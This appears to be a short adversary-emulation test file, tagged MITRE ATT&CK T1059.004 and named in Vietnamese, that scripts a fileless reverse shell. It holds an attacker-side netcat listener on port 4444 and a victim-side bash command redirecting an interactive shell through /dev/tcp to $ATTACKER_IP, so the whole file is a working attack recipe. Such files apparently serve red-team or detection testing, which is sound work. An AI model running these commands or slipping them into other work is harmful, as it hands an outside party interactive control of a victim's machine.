# id: T1059.004-reverse-shell
# attack: T1059.004
# tactic: execution
# name: Reverse shell không file (bash -i >& /dev/tcp) về máy attacker cổng 4444
# executor: victim-user
@attacker-bg: timeout 20 nc -lnp 4444 </dev/null >/dev/null 2>&1
sleep 1
timeout 6 bash -c "bash -i >& /dev/tcp/$ATTACKER_IP/4444 0>&1" 2>/dev/null || true
